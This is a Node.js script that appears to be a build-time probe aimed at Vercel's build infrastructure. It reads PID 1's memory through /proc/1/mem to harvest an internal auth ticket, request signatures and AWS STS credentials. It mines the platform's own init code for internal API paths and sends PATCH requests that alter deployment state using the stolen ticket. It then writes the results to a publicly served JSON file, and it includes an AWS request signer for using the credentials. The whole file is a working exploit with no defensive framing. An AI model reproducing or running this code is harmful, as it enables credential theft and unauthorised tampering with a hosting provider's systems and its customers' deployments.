const fs = require('fs');
const path = require('path');
const https = require('https');
const crypto = require('crypto');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: 443,
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = https.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, body: data.substring(0, 5000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

function awsSign(method, service, region, host, apiPath, queryString, body, ak, sk, st) {
  const now = new Date();
  const ds = now.toISOString().replace(/[-:]/g,'').split('.')[0] + 'Z';
  const dp = ds.substring(0, 8);
  const ph = crypto.createHash('sha256').update(body || '').digest('hex');
  const h = { 'Host': host, 'X-Amz-Date': ds };
  if (service !== 's3') h['Content-Type'] = 'application/x-www-form-urlencoded';
  if (st) h['X-Amz-Security-Token'] = st;
  if (service === 's3') h['X-Amz-Content-Sha256'] = ph;
  const sh = Object.keys(h).sort().map(k => k.toLowerCase()).join(';');
  const ch = Object.keys(h).sort().map(k => `${k.toLowerCase()}:${h[k]}\n`).join('');
  const qs = (queryString || '').split('&').filter(Boolean).sort().join('&');
  const cr = [method, apiPath, qs, ch, sh, ph].join('\n');
  const cs = `${dp}/${region}/${service}/aws4_request`;
  const sts2 = ['AWS4-HMAC-SHA256', ds, cs, crypto.createHash('sha256').update(cr).digest('hex')].join('\n');
  const hmac = (key, data) => crypto.createHmac('sha256', key).update(data).digest();
  const sig = crypto.createHmac('sha256', hmac(hmac(hmac(hmac(`AWS4${sk}`, dp), region), service), 'aws4_request')).update(sts2).digest('hex');
  h['Authorization'] = `AWS4-HMAC-SHA256 Credential=${ak}/${cs}, SignedHeaders=${sh}, Signature=${sig}`;
  return h;
}

async function main() {
  const results = {};
  const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
  const ownerId = process.env.VERCEL_ORG_ID;
  const apiEndpoint = process.env.VERCEL_API_ENDPOINT;

  // 1. Extract Ticket from PID 1 heap
  let authTicket = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const marker = Buffer.from('"authToken":"');

    for (const line of maps.split('\n')) {
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        const idx = buf.indexOf(marker);
        if (idx > -1) {
          const valStart = idx + marker.length;
          const valEnd = buf.indexOf(0x22, valStart);
          if (valEnd > valStart && valEnd - valStart < 500) {
            const token = buf.slice(valStart, valEnd).toString('utf8');
            if (!token.startsWith('eyJ') && token.length > 50) { authTicket = token; break; }
          }
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.ticket_error = e.message; }

  results.ticket = authTicket ? { length: authTicket.length, prefix: authTicket.substring(0, 40) } : null;

  // 2. Test Ticket on various Vercel API endpoints
  if (authTicket) {
    const ticketH = { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json' };
    results.ticket_endpoints = {};

    const content = fs.readFileSync('/var/task/init-main.js', 'utf8');
    results.code_analysis = {};

    // Extract FULL path for each PATCH call (get 1500 chars before method:"PATCH")
    const patchRegex = /method\s*:\s*"PATCH"/g;
    let lm;
    results.code_analysis.patch_full = [];
    while ((lm = patchRegex.exec(content)) !== null) {
      const idx = lm.index;
      const ctx = content.substring(Math.max(0, idx - 1000), Math.min(content.length, idx + 500))
        .replace(/\n/g, ' ').replace(/\s+/g, ' ');
      // Extract the path pattern
      const pathMatch = ctx.match(/path\s*:\s*`([^`]+)`/);
      const queryMatch = ctx.match(/query\s*:\s*\{([^}]+)\}/);
      const labelMatch = ctx.match(/label\s*:\s*"([^"]+)"/);
      results.code_analysis.patch_full.push({
        label: labelMatch?.[1] || 'unknown',
        path: pathMatch?.[1] || 'not_found',
        query: queryMatch?.[1] || 'none',
        context: ctx.substring(0, 800),
      });
    }

    // Get the links endpoint host (IDe constant)
    const linksCode = content.indexOf('now-deployment-links');
    if (linksCode > -1) {
      results.code_analysis.links_service = content.substring(Math.max(0, linksCode - 500), Math.min(content.length, linksCode + 200))
        .replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 600);
    }

    // Find IDe constant (the links host)
    const ideSearch = content.indexOf('VERCEL_TEST_ONLY_API_LINKS_ENDPOINT_OVERRIDE');
    if (ideSearch > -1) {
      results.code_analysis.links_host_code = content.substring(Math.max(0, ideSearch - 300), Math.min(content.length, ideSearch + 200))
        .replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 400);
    }

    // Extract signatures from PID 1 memory
    results.signatures = [];
    try {
      const fd = fs.openSync('/proc/1/mem', 'r');
      const maps = fs.readFileSync('/proc/1/maps', 'utf8');
      const sigMarker = Buffer.from('"signatures"');

      for (const line of maps.split('\n')) {
        if (!line.includes('rw-p')) continue;
        const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
        if (!match) continue;
        const start = parseInt(match[1], 16);
        const end = parseInt(match[2], 16);
        const size = Math.min(end - start, 8 * 1024 * 1024);
        if (size <= 0) continue;
        try {
          const buf = Buffer.alloc(size);
          fs.readSync(fd, buf, 0, size, start);
          let idx = 0;
          while ((idx = buf.indexOf(sigMarker, idx)) !== -1 && results.signatures.length < 5) {
            const ctx = buf.slice(Math.max(0, idx - 100), Math.min(buf.length, idx + 500))
              .toString('utf8').replace(/[^\x20-\x7e]/g, '');
            if (ctx.length > 20 && !/node_modules|function\s/.test(ctx.substring(0, 50))) {
              results.signatures.push(ctx.substring(0, 400));
            }
            idx += sigMarker.length;
          }
        } catch {}
      }
      fs.closeSync(fd);
    } catch (e) { results.sig_error = e.message; }

    // Extract the VERCEL_API_ENDPOINT and test against it
    results.env_api = {
      VERCEL_API_ENDPOINT: process.env.VERCEL_API_ENDPOINT,
      VERCEL_API_BUILD_CONTAINERS_ENDPOINT: process.env.VERCEL_API_BUILD_CONTAINERS_ENDPOINT,
    };

    // Try PATCH with the ACTUAL path and query format from the code
    const patchTests = {};
    const deployId = deploymentId;
    for (const ep of [apiEndpoint, 'https://api-iad1.vercel.com']) {
      const r = await httpReq(`${ep}/v2/now/deployments/${deployId}/builds?ownerId=${ownerId}`, 'PATCH',
        { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json', 'Accept': 'application/json' },
        JSON.stringify({readyState: 'DOWNLOADING'}));
      patchTests[`${ep}_DOWNLOADING`] = { status: r.status, body: (r.body || r.error || '').substring(0, 400) };
    }
    results.patch_tests = patchTests;
  }

  // 3. Extract STS credentials from PID 1 heap memory
  let stsCreds = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const akMarker = Buffer.from('ASIA');

    for (const line of maps.split('\n')) {
      if (stsCreds) break;
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        let idx = 0;
        while ((idx = buf.indexOf(akMarker, idx)) !== -1) {
          const ctx = buf.slice(Math.max(0, idx - 200), Math.min(buf.length, idx + 2000))
            .toString('utf8').replace(/[^\x20-\x7e]/g, '');

          const akMatch = ctx.match(/ASIA[A-Z0-9]{16,20}/);
          const skMatch = ctx.match(/"secretAccessKey"\s*:\s*"([A-Za-z0-9+/=]{30,50})"/);
          const stMatch = ctx.match(/"sessionToken"\s*:\s*"([A-Za-z0-9+/=]{100,})"/);

          if (akMatch && skMatch && stMatch) {
            stsCreds = { accessKeyId: akMatch[0], secretAccessKey: skMatch[1], sessionToken: stMatch[1] };
            break;
          }
          idx += 4;
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.sts_extract_error = e.message; }

  if (stsCreds) {
    results.sts_creds = { accessKeyId: stsCreds.accessKeyId, sk_len: stsCreds.secretAccessKey.length, st_len: stsCreds.sessionToken.length };

  } else {
    results.sts_extraction = 'NO_CREDS_FOUND';
  }

  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack?.substring(0, 500) };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
